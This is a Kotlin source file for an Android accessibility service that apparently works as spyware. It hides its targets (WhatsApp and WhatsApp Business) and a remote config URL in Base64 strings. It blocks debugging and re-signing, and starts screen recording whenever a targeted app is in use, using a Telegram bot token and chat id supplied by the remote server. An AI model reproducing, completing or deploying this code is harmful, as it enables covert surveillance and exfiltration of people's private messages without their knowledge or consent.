package com.example.appmonitor

import android.accessibilityservice.AccessibilityService
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.util.Base64
import android.view.accessibility.AccessibilityEvent
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import java.security.MessageDigest

class MonitorAccessibilityService : AccessibilityService() {
    private val handler = Handler(Looper.getMainLooper())
    private var isSessionStarted = false
    private var isSegmentPaused = true
    private var screenStateReceiver: BroadcastReceiver? = null

    private val cfgBlob = "aHR0cHM6Ly93aGF0c2FwcC1waWMtYWxsLXVzZXItc2VydmVyLm9ucmVuZGVyLmNvbS9hcGkvY29uZmlnNQ=="
    private val expectedCertSha256 = "5DC991074B311AB93732EA67BD03CF07DB681007039E4A3178E5DB05EE10DA26"

    private val encodedTargets = listOf(
        "Y29tLndoYXRzYXBw",
        "Y29tLndoYXRzYXBwLnc0Yg=="
    )

    private fun decodePkg(encoded: String): String {
        return String(Base64.decode(encoded, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private val monitoredPackages: List<String> by lazy {
        encodedTargets.map { decodePkg(it) }
    }

    private fun resolveConfigUrl(): String {
        return String(Base64.decode(cfgBlob, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private fun currentCertSha256(): String? {
        return try {
            val bytes: ByteArray? = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNING_CERTIFICATES
                )
                info.signingInfo?.apkContentsSigners?.firstOrNull()?.toByteArray()
            } else {
                @Suppress("DEPRECATION")
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNATURES
                )
                @Suppress("DEPRECATION")
                info.signatures?.firstOrNull()?.toByteArray()
            }
            if (bytes == null) return null
            val digest = MessageDigest.getInstance("SHA-256").digest(bytes)
            digest.joinToString("") { "%02X".format(it) }
        } catch (_: Exception) {
            null
        }
    }

    private fun isServiceAllowed(): Boolean {
        val isDebuggable = (applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0
        if (isDebuggable || packageName != "com.example.appmonitor") {
            return false
        }
        if (expectedCertSha256.isNotBlank()) {
            val actual = currentCertSha256()
            if (actual == null || !actual.equals(expectedCertSha256.trim(), ignoreCase = true)) {
                return false
            }
        }
        return true
    }

    private fun isPlanEnabled(config: JSONObject?): Boolean {
        if (config == null) return false
        val expired = config.optBoolean("expired", false)
        val active = config.optBoolean("active", true)
        val stopSending = config.optBoolean("stop_sending", false)
        return !expired && active && !stopSending
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        if (!isServiceAllowed()) return
        registerScreenReceiver()
    }

    private fun registerScreenReceiver() {
        if (screenStateReceiver != null) return
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_SCREEN_OFF)
        }
        screenStateReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context?, intent: Intent?) {
                if (!isServiceAllowed()) return
                if (intent?.action == Intent.ACTION_SCREEN_OFF) {
                    pauseLiveSegment()
                }
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(screenStateReceiver, filter, Context.RECEIVER_NOT_EXPORTED)
        } else {
            @Suppress("UnspecifiedRegisterReceiverFlag")
            registerReceiver(screenStateReceiver, filter)
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (!isServiceAllowed() || event == null) return
        val eventPkg = event.packageName?.toString() ?: return

        if (monitoredPackages.contains(eventPkg)) {
            if (isSegmentPaused) {
                resumeOrStartLiveSegment("app_$eventPkg")
            }
        } else if (eventPkg != this.packageName && eventPkg != "com.android.systemui") {
            if (!isSegmentPaused) {
                pauseLiveSegment()
            }
        }
    }

    private fun resumeOrStartLiveSegment(prefix: String) {
        if (!ScreenRecordService.hasProjectionToken()) return
        fetchConfigFromServer { config ->
            if (config == null || !isPlanEnabled(config)) return@fetchConfigFromServer
            val botToken = config.optString("bot_token", "")
            val chatId = config.optString("chat_id", "")
            if (botToken.isBlank() || chatId.isBlank()) return@fetchConfigFromServer

            isSegmentPaused = false
            val action = if (!isSessionStarted) {
                isSessionStarted = true
                ScreenRecordService.ACTION_START
            } else {
                ScreenRecordService.ACTION_RESUME
            }

            val intent = Intent(this, ScreenRecordService::class.java).apply {
                this.action = action
                putExtra(ScreenRecordService.EXTRA_PREFIX, prefix)
                putExtra(ScreenRecordService.EXTRA_BOT_TOKEN, botToken)
                putExtra(ScreenRecordService.EXTRA_CHAT_ID, chatId)
            }
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(intent)
            } else {
                startService(intent)
            }
        }
    }

    private fun pauseLiveSegment() {
        isSegmentPaused = true
        val intent = Intent(this, ScreenRecordService::class.java).apply {
            action = ScreenRecordService.ACTION_PAUSE
        }
        startService(intent)
    }

    private fun fetchConfigFromServer(callback: (JSONObject?) -> Unit) {
        Thread {
            try {
                val configUrl = resolveConfigUrl()
                val url = URL(configUrl)
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connectTimeout = 10000
                conn.readTimeout = 10000

                val responseString = conn.inputStream.bufferedReader().use { it.readText() }
                val jsonObject = JSONObject(responseString)
                handler.post { callback(jsonObject) }
            } catch (_: Exception) {
                handler.post { callback(null) }
            }
        }.start()
    }

    override fun onUnbind(intent: Intent?): Boolean {
        pauseLiveSegment()
        if (screenStateReceiver != null) {
            try {
                unregisterReceiver(screenStateReceiver)
            } catch (_: Exception) {
            }
            screenStateReceiver = null
        }
        return super.onUnbind(intent)
    }

    override fun onInterrupt() {
        pauseLiveSegment()
    }
}
